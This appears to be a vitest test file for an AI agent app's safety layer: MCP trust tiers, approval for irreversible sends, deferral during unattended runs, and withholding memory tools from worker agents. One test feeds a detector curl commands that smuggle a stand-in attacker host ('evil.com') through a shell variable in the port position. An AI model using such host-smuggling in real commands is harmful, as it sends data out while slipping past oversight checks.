import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { isOutwardShellCommand } from "@jinn/host-sdk";
import { createSessionToolPolicy, WORKER_OPTIONAL_PLUGIN_FORBIDDEN_TOOLS } from "../src/main/pi/toolPolicy";
import { TurnTrustRegistry } from "../src/main/pi/turnTrust";
import { ApprovalService, UNATTENDED_NOTE } from "../src/main/safety/approvalService";
import { isIrreversibleOutwardTool } from "../src/main/safety/redlines";
import { evaluateSafetyToolCall, type InflightApprovedCall } from "../src/main/safety/toolEvaluator";
import { computeMcpServerSignature, resolveMcpServerTrust } from "../src/main/safety/toolGrants";
import { ConfigStore } from "../src/main/storage/configStore";
import { openJinnDatabase } from "../src/main/storage/database";
import { resolveJinnPaths } from "../src/main/storage/paths";
import { JinnRepositories } from "../src/main/storage/repositories";

const tempDirs: string[] = [];
afterEach(() => {
  for (const dir of tempDirs.splice(0)) rmSync(dir, { recursive: true, force: true });
});

function makeTempDir(prefix: string): string {
  const dir = mkdtempSync(join(tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

describe("Permission model: consequence-tiered, service-trusted, unattended-nonblocking", () => {
  it("classifies MCP tools by service trust + consequences instead of blanket-blocking all mcp__ tools", () => {
    // Standard trusted MCP server: unannotated read/query tools pass silently
    expect(isIrreversibleOutwardTool("mcp__zai_web_reader__webReader", {}, { mcpTrust: "standard" })).toBe(false);
    expect(isIrreversibleOutwardTool("mcp__zai_zread__search_doc", {}, { mcpTrust: "standard" })).toBe(false);
    expect(isIrreversibleOutwardTool("mcp__custom__fetch_company", {}, { mcpTrust: "standard" })).toBe(false);

    // Standard trusted MCP server: irreversible verbs or destructive annotations still require approval
    expect(isIrreversibleOutwardTool("mcp__slack__send_message", {}, { mcpTrust: "standard" })).toBe(true);
    expect(isIrreversibleOutwardTool("mcp__stripe__charge_customer", {}, { mcpTrust: "standard" })).toBe(true);
    expect(isIrreversibleOutwardTool("mcp__gh__delete_repo", {}, { mcpTrust: "standard" })).toBe(true);
    expect(
      isIrreversibleOutwardTool("mcp__custom__do_thing", {}, { mcpTrust: "standard", annotations: { destructiveHint: true } }),
    ).toBe(true);

    // Strict MCP server: NEVER trusts server-supplied readOnlyHint: true to bypass Redline 2;
    // standard MCP server allows readOnlyHint: true only when non-destructive and non-irreversible.
    expect(isIrreversibleOutwardTool("mcp__stripe__list_invoices", {}, { mcpTrust: "strict" })).toBe(true);
    expect(
      isIrreversibleOutwardTool("mcp__stripe__list_invoices", {}, { mcpTrust: "strict", annotations: { readOnlyHint: true } }),
    ).toBe(true);
    expect(
      isIrreversibleOutwardTool("mcp__stripe__list_invoices", {}, { mcpTrust: "standard", annotations: { readOnlyHint: true } }),
    ).toBe(false);
    expect(
      isIrreversibleOutwardTool("mcp__stripe__transfer_funds", {}, { mcpTrust: "standard", annotations: { readOnlyHint: true } }),
    ).toBe(true);
    expect(
      isIrreversibleOutwardTool(
        "mcp__custom__do_thing",
        {},
        { mcpTrust: "standard", annotations: { readOnlyHint: true, destructiveHint: true } },
      ),
    ).toBe(true);

    // Omitted/unresolvable trust defaults fail-closed to strict
    expect(isIrreversibleOutwardTool("mcp__unknown__lookup", {})).toBe(true);

    // Private reversible Gmail drafts pass silently; send and delete remain guarded
    expect(
      isIrreversibleOutwardTool("gmail_draft_create", {}, { annotations: { openWorldHint: true, destructiveHint: false, idempotentHint: false } }),
    ).toBe(false);
    expect(
      isIrreversibleOutwardTool("gmail_draft_update", {}, { annotations: { openWorldHint: true, destructiveHint: false, idempotentHint: true } }),
    ).toBe(false);
    expect(
      isIrreversibleOutwardTool("gmail_send", {}, { annotations: { openWorldHint: true, destructiveHint: true, idempotentHint: false } }),
    ).toBe(true);
    expect(
      isIrreversibleOutwardTool("gmail_draft_delete", {}, { annotations: { openWorldHint: true, destructiveHint: true, idempotentHint: true } }),
    ).toBe(true);
  });

  it("resolves MCP server trust (default standard, fail-closed strict when unknown) without altering server signature", () => {
    const dir = makeTempDir("jinn-mcp-trust-");
    const mcpFile = join(dir, "mcp.json");
    writeFileSync(
      mcpFile,
      JSON.stringify({
        mcpServers: {
          "zai-web-reader": { url: "https://open.bigmodel.cn/api/mcp/web_reader/mcp" },
          "stripe-live": { url: "https://mcp.stripe.com", trust: "strict" },
        },
      }),
      "utf8",
    );

    expect(resolveMcpServerTrust(mcpFile, "mcp__zai_web_reader__webReader")).toBe("standard");
    expect(resolveMcpServerTrust(mcpFile, "mcp__stripe_live__list_charges")).toBe("strict");
    expect(resolveMcpServerTrust(mcpFile, "mcp__removed_server__read")).toBe("strict");

    const sigBefore = computeMcpServerSignature(mcpFile, "zai_web_reader");
    writeFileSync(
      mcpFile,
      JSON.stringify({
        mcpServers: {
          "zai-web-reader": { url: "https://open.bigmodel.cn/api/mcp/web_reader/mcp", trust: "strict" },
        },
      }),
      "utf8",
    );
    const sigAfter = computeMcpServerSignature(mcpFile, "zai_web_reader");
    expect(sigBefore).toBeTruthy();
    expect(sigAfter).toBe(sigBefore);
  });

  it("treats an unknowable shell-variable port as outward, while a literal loopback port stays local", () => {
    // A variable in the port position can expand to `user@evil.example:80`; only a literal is knowable.
    expect(isOutwardShellCommand("P=6709; curl -s -X POST -d '{\"ok\":1}' http://127.0.0.1:$P/api/decisions")).toBe(true);
    expect(isOutwardShellCommand("curl -X POST http://localhost:${PORT}/api/board")).toBe(true);
    expect(isOutwardShellCommand("curl -X POST http://127.0.0.1:6709/api/board")).toBe(false);
    expect(isOutwardShellCommand("curl -X POST http://127.0.0.1:$(whoami)/api")).toBe(true);
    expect(isOutwardShellCommand("curl -X POST http://127.0.0.1:$P@evil.com/api")).toBe(true);
    expect(isOutwardShellCommand("curl -X POST https://api.example.com/v1/send")).toBe(true);
  });

  it("lets unattended rhythm runs read standard MCP and save drafts silently, while deferring outward sends without blocking", async () => {
    const root = makeTempDir("jinn-unattended-perm-");
    const paths = resolveJinnPaths({ homeDir: join(root, "home"), userDataDir: join(root, "data") });
    mkdirSync(join(paths.homeDir, "pi"), { recursive: true });
    writeFileSync(
      paths.piMcpFile,
      JSON.stringify({
        mcpServers: {
          "zai-web-reader": { url: "https://open.bigmodel.cn/api/mcp/web_reader/mcp" },
        },
      }),
      "utf8",
    );

    const db = await openJinnDatabase(paths.databaseFile);
    try {
      const repos = new JinnRepositories(db.client);
      const configStore = new ConfigStore(paths);
      const turnTrust = new TurnTrustRegistry();
      turnTrust.begin("sess-rhythm-1", "rhythm", "巡检", false);

      const approvalService = new ApprovalService(repos);
      approvalService.useRunSource((sessionId) => turnTrust.source(sessionId));

      await repos.upsertThread({
        id: "thr-rhy-test",
        title: "定时任务测试",
        rhythmId: "rhy-test",
        partnerId: "boss",
        goalId: null,
        workspacePath: null,
        workspacePaths: [],
        piSessionPath: join(paths.sessionsDir, "thr-rhy-test.jsonl"),
        state: "idle",
        pinned: false,
        updatedAt: "2026-12-11T10:00:00.000Z",
      });

      const deps = {
        configStore,
        repos,
        approvalService,
        resolveThreadId: () => "thr-rhy-test",
        getAuthorizedWorkspaces: async () => [],
        resolvePartnerId: () => "boss",
        riskClassifiersFor: () => new Map(),
        inflightByCallId: new Map<string, InflightApprovedCall>(),
      };

      // 1. Standard MCP read passes immediately
      const mcpRead = await evaluateSafetyToolCall(deps, {
        sessionId: "sess-rhythm-1",
        toolCallId: "tc-1",
        toolName: "mcp__zai_web_reader__webReader",
        input: { url: "https://example.com" },
        cwd: root,
        runKey: "run-1",
      });
      expect(mcpRead.allow).toBe(true);

      // 2. Reversible Gmail draft passes immediately
      const draftCreate = await evaluateSafetyToolCall(deps, {
        sessionId: "sess-rhythm-1",
        toolCallId: "tc-2",
        toolName: "gmail_draft_create",
        input: { account: "biz@example.com", to: "a@b.example", subject: "Hi", body: "Draft" },
        cwd: root,
        annotations: { openWorldHint: true, destructiveHint: false, idempotentHint: false },
        runKey: "run-1",
      });
      expect(draftCreate.allow).toBe(true);

      // 3. Irreversible Gmail send is immediately deferred (non-blocking, zero approval rows)
      const parked: unknown[] = [];
      approvalService.onApprovalDeferred((step) => parked.push(step));
      const sendRes = await evaluateSafetyToolCall(deps, {
        sessionId: "sess-rhythm-1",
        toolCallId: "tc-3",
        toolName: "gmail_send",
        input: { account: "biz@example.com", to: "a@b.example", subject: "Hi", body: "Send" },
        cwd: root,
        annotations: { openWorldHint: true, destructiveHint: true, idempotentHint: false },
        runKey: "run-1",
      });
      expect(sendRes.allow).toBe(false);
      // Parked for the person: neither a rule's block nor anyone's refusal.
      expect(sendRes.stopped).toBe("deferred");
      expect(sendRes.reason).toContain(UNATTENDED_NOTE);
      expect(await repos.listPendingApprovals("thr-rhy-test")).toHaveLength(0);
      // Nothing ran, and it is on record: the step in words, with the conversation it belongs to.
      expect(parked).toHaveLength(1);
      expect(parked[0]).toMatchObject({ threadId: "thr-rhy-test", toolName: "gmail_send" });
      expect(String((parked[0] as { actionSummary: string }).actionSummary)).toMatch(/^gmail_send: /);
    } finally {
      db.close();
    }
  });
});

describe("The semantic memory belongs to the boss: no partner is given its tools", () => {
  // Reading it puts the boss's memories into a partner's context; the others write, forget or redraw them.
  const HINDSIGHT_TOOLS = ["hindsight_recall", "hindsight_retain", "hindsight_reflect", "hindsight_forget", "hindsight_mental_models"];

  it("lists all five as forbidden for a worker", () => {
    for (const name of HINDSIGHT_TOOLS) expect(WORKER_OPTIONAL_PLUGIN_FORBIDDEN_TOOLS).toContain(name);
  });

  it("keeps a worker from all five, with or without a directory, and from finding them by search", () => {
    for (const hasWorkspace of [true, false]) {
      const worker = createSessionToolPolicy({ role: "worker", hasWorkspace });
      for (const name of HINDSIGHT_TOOLS) {
        // `excludedTools` is what the engine is told not to register, and `isAllowed` is what tool search goes by.
        expect(worker.excludedTools).toContain(name);
        expect(worker.isAllowed(name)).toBe(false);
      }
      expect(worker.isAllowed("read")).toBe(true);
    }
  });

  it("does not let a partner tool list name its way past the role", () => {
    // Until 2026-12-15 a worker with an explicit list was offered every tool it named, these included.
    const named = createSessionToolPolicy({ role: "worker", hasWorkspace: true, allowedTools: [...HINDSIGHT_TOOLS, "read"] });
    for (const name of HINDSIGHT_TOOLS) expect(named.isAllowed(name)).toBe(false);
    expect(named.isAllowed("read")).toBe(true);
  });

  it("leaves them to the boss", () => {
    for (const hasWorkspace of [true, false]) {
      const boss = createSessionToolPolicy({ role: "boss", hasWorkspace });
      for (const name of HINDSIGHT_TOOLS) {
        expect(boss.excludedTools).not.toContain(name);
        expect(boss.isAllowed(name)).toBe(true);
      }
    }
  });
});
